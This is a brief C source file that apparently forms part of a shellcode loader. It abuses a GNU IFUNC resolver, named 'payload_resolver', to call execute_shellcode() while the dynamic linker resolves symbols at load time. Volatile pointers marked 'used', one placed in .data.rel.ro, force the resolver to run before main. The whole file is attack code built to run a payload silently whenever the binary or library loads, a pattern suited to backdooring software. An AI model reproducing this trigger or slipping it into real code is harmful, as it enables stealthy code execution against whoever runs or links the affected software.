#include "executor.h"

// IFUNC trigger
static void dummy_func(void){};

static void* payload_resolver(void) {
    execute_shellcode();
    return (void*)dummy_func;
}

void __attribute__((ifunc("payload_resolver"))) _init_payload(void);

void (*volatile trigger_ifunc)(void) __attribute__((used, section(".data.rel.ro"))) = _init_payload;

static void (*volatile trigger_ifunc2)(void) __attribute__((used)) = _init_payload;